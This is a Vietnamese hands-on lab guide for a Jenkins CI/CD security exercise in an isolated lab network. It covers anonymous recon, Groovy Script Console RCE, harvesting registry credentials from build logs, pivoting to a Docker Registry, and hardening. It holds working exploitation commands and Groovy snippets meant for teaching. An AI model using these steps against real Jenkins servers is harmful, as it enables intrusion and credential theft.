# HƯỚNG DẪN THỰC HÀNH — Bảo mật CI/CD Pipeline (Jenkins)

## 1. Giới thiệu lab

| Thông tin | Chi tiết |
|---|---|
| Tên lab | `dso-cicd-jenkins` |
| Mức độ | Nâng cao |
| Công cụ | Firefox (thao tác trực tiếp trên giao diện web Jenkins: dashboard, Script Console, console log), curl, jq, grep, tar |

Mục tiêu: khai thác một máy chủ Jenkins cấu hình sai (truy cập ẩn danh, Script Console mở), đạt RCE lấy flag trên máy CI, trích xuất credential registry bị lộ, pivot sang Docker Registry v2 lấy flag thứ hai, rồi hardening Jenkins.

## 2. Kịch bản

Sinh viên đóng vai attacker trong mạng nội bộ ACME DevOps. Máy `client` (172.39.0.30) có terminal. Mục tiêu: `jenkins` (172.39.0.10:8080) và `registry` (172.39.0.20:5000). Chỉ `client` có terminal.

```
client ---recon REST---> jenkins ---Script Console RCE---> flag_ci
       ---creds lo trong build log---> pivot (Basic Auth) ---> registry ---> flag_pivot
       ---RCE dat lai bao mat---> hardening jenkins
```

## 3. Kiến thức bổ trợ

Jenkins tách Authentication (bạn là ai) và Authorization (được làm gì). Cấu hình "anyone can do anything" cho phép người chưa đăng nhập đọc/điều khiển Jenkins (MITRE T1078). Script Console (`/script`, `/scriptText`) chạy Groovy trong tiến trình Jenkins → RCE (T1059). Credential hay bị lộ trong build log, biến môi trường job, hoặc credential store. Pivot bằng credential hợp lệ (T1078) khó bị phát hiện. Hardening: bật xác thực, thu hồi quyền ẩn danh, khóa Script Console, quản lý secret bằng Credentials Plugin + mask log.

## 4. Các nhiệm vụ của bài thực hành

Khởi động bằng `imodule https://github.com/namlt04/do-an-2026/raw/refs/heads/master/imodule/dso-cicd-jenkins.tar`, sau đó `labtainer dso-cicd-jenkins`. Máy `client` đã cài sẵn **Firefox**.

> **Cách làm hybrid (GUI + dòng lệnh):** Jenkins là ứng dụng web nên bài này **thao tác trực tiếp trên giao diện Jenkins bằng Firefox** (xem dashboard, dùng Script Console để chạy lệnh, đọc console log của build) để hiểu rõ bản chất cấu hình sai. Các bước **lưu flag/credential vào file** và **pivot sang Docker Registry** (API v2, cần Basic Auth) vẫn dùng dòng lệnh. Lưu ý: hệ thống chấm đọc nội dung các file `~/flag_ci.txt`, `~/regpass_loot.txt`, `~/flag_pivot.txt`, `~/recon.txt`, `~/harden_verify.txt`, nên **bước lưu file bằng `curl ... | tee` là bắt buộc** dù bạn đã xem kết quả trên trình duyệt.

### Nhiệm vụ 1 — `recon_jenkins`

**Bước 1 (GUI):** Mở **Firefox** và truy cập Jenkins:
```
http://jenkins:8080/
```
Quan sát: trang chủ Jenkins mở ra **mà không cần đăng nhập** (anonymous) — đã là một dấu hiệu cấu hình sai. Phiên bản Jenkins hiển thị ở **góc dưới bên phải** mọi trang. Danh sách job (ví dụ `build-app`) nằm ngay trên dashboard. Có thể mở `http://jenkins:8080/api/json?pretty=true` trên trình duyệt để xem REST API trả JSON ở trạng thái ẩn danh.

**Bước 2 (lưu artifact — dòng lệnh):** Ghi lại bằng chứng recon vào file để chấm điểm:
```bash
curl -s -D - -o /dev/null http://jenkins:8080/ | grep -i X-Jenkins | tee ~/recon.txt
curl -s "http://jenkins:8080/api/json?pretty=true" | jq '.jobs[]?.name' | tee -a ~/recon.txt
echo "job: build-app" >> ~/recon.txt
```

Điều kiện: lấy được phiên bản Jenkins (header `X-Jenkins`) và liệt kê được job ở trạng thái ẩn danh (lưu `~/recon.txt`). Câu hỏi: việc người chưa đăng nhập đọc được REST API/dashboard nói lên cấu hình authorization nào đang sai?

### Nhiệm vụ 2 — `rce_script_console`

**Bước 1 (GUI):** Trong **Firefox**, mở **Script Console** của Jenkins:
```
http://jenkins:8080/script
```
Trang này là một ô nhập Groovy kèm nút **Run**. Dán đoạn sau vào ô và bấm **Run** để chạy lệnh hệ điều hành ngay trong tiến trình Jenkins (RCE):
```groovy
println "id".execute().text
```
Kết quả (`uid=...` của tiến trình Jenkins) hiện ngay dưới ô nhập → xác nhận RCE. Tiếp tục đọc flag trên máy CI bằng cách dán và Run:
```groovy
println new File("/var/jenkins_home/flag_ci.txt").text
```
Flag hiển thị ngay trên trang.

**Bước 2 (lưu Flag — dòng lệnh):** Lưu `flag_ci` vào file để chấm điểm (gọi cùng endpoint `scriptText` mà Script Console dùng ở trên):
```bash
curl -s --data-urlencode 'script=println new File("/var/jenkins_home/flag_ci.txt").text' \
  http://jenkins:8080/scriptText | tr -d '\r\n ' | tee ~/flag_ci.txt
```

Điều kiện: thực thi được Groovy trên máy CI và lưu `flag_ci` vào `~/flag_ci.txt`. Câu hỏi: vì sao Script Console tương đương RCE toàn quyền trên máy CI?

### Nhiệm vụ 3 — `harvest_creds`

**Bước 1 (GUI):** Trong **Firefox**, mở console log của lần build gần nhất để đọc trực tiếp:
```
http://jenkins:8080/job/build-app/lastBuild/console
```
(hoặc bản thuần văn bản `http://jenkins:8080/job/build-app/lastBuild/consoleText`). Tìm dòng `docker login ... -p <mật khẩu>` hoặc chuỗi chứa `deployer` → credential registry bị in lộ trong log build.

**Bước 2 (trích & lưu — dòng lệnh):**
```bash
curl -s "http://jenkins:8080/job/build-app/lastBuild/consoleText" | tee ~/buildlog.txt | grep -Ei 'login|pass|deployer'
grep -o '\-p [^ ]*' ~/buildlog.txt | head -1 | awk '{print $2}' | tr -d '\r\n' | tee ~/regpass_loot.txt
echo "deployer:$(cat ~/regpass_loot.txt)" | tee ~/creds.txt
```

Điều kiện: trích được mật khẩu registry (lưu `~/regpass_loot.txt`, định dạng user:pass ở `~/creds.txt`). Câu hỏi: trong ba nguồn lộ lọt, nguồn nào nguy hiểm nhất với người chỉ có quyền đọc job?

### Nhiệm vụ 4 — `pivot_registry`

> Bước này **giữ nguyên dòng lệnh**: Docker Registry v2 API dùng Basic Auth và trả manifest/blob nhị phân — không phù hợp thao tác bằng trình duyệt. Dùng credential vừa đánh cắp để xác thực và kéo layer.

```bash
RP=$(cat ~/regpass_loot.txt)
curl -s -u "deployer:$RP" http://registry:5000/v2/_catalog | jq
MAN=$(curl -s -u "deployer:$RP" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' http://registry:5000/v2/acme/app/manifests/1.0)
DIG=$(echo "$MAN" | grep -o 'sha256:[0-9a-f]\{64\}' | tail -1)
curl -s -u "deployer:$RP" "http://registry:5000/v2/acme/app/blobs/$DIG" -o ~/layer.tar
cd ~ && tar -xzf ~/layer.tar
grep -o 'flag_pivot=.*' ~/flag_pivot.txt | cut -d= -f2 | tr -d '\r\n ' > ~/fp && mv ~/fp ~/flag_pivot.txt
cat ~/flag_pivot.txt
```

Điều kiện: xác thực registry bằng credential đánh cắp và lấy `flag_pivot` (lưu `~/flag_pivot.txt`). Câu hỏi: vì sao pivot bằng credential hợp lệ (T1078) khó phát hiện hơn khai thác lỗ hổng phần mềm?

### Nhiệm vụ 5 — `harden_jenkins`

Dùng chính quyền RCE để khắc phục: bật xác thực, thu hồi quyền của người dùng ẩn danh (chỉ dùng API lõi của Jenkins).

**Bước 1 (GUI):** Mở lại **Script Console** (`http://jenkins:8080/script`) trong Firefox, dán đoạn Groovy sau và bấm **Run** để bật xác thực và chặn truy cập ẩn danh (sau khi Run, Jenkins sẽ bắt đầu yêu cầu đăng nhập):
```groovy
import jenkins.model.*; import hudson.security.*
def j=Jenkins.instance
def r=new HudsonPrivateSecurityRealm(false); r.createAccount("admin","StrongPass_123"); j.setSecurityRealm(r)
def s=new FullControlOnceLoggedInAuthorizationStrategy(); s.setAllowAnonymousRead(false); j.setAuthorizationStrategy(s)
j.save(); println "hardened"
```

**Bước 2 (xác minh — dòng lệnh):** Kiểm chứng rằng truy cập ẩn danh nay bị chặn (trả 401/403) và lưu bằng chứng vào file để chấm:
```bash
AC=$(curl -s -o /dev/null -w '%{http_code}' http://jenkins:8080/api/json)
SC=$(curl -s -o /dev/null -w '%{http_code}' --data-urlencode 'script=println 1' http://jenkins:8080/scriptText)
printf 'api_anonymous=%s\nscript_anonymous=%s\n' "$AC" "$SC" | tee ~/harden_verify.txt
```

Điều kiện: sau hardening, truy vấn REST API và `scriptText` ở trạng thái ẩn danh trả về 401/403 (lưu `~/harden_verify.txt`). Câu hỏi: biện pháp hardening nào có hiệu quả chi phí cao nhất (chặn nhiều bước nhất với ít thay đổi nhất)?

Sau khi hoàn thành, chạy `checkwork` để kiểm tra kết quả.

## 5. Ánh xạ khung tham chiếu

OWASP CI/CD Top 10 (CICD-SEC-1,4,6,7); MITRE ATT&CK T1078 Valid Accounts, T1059 Command and Scripting Interpreter.
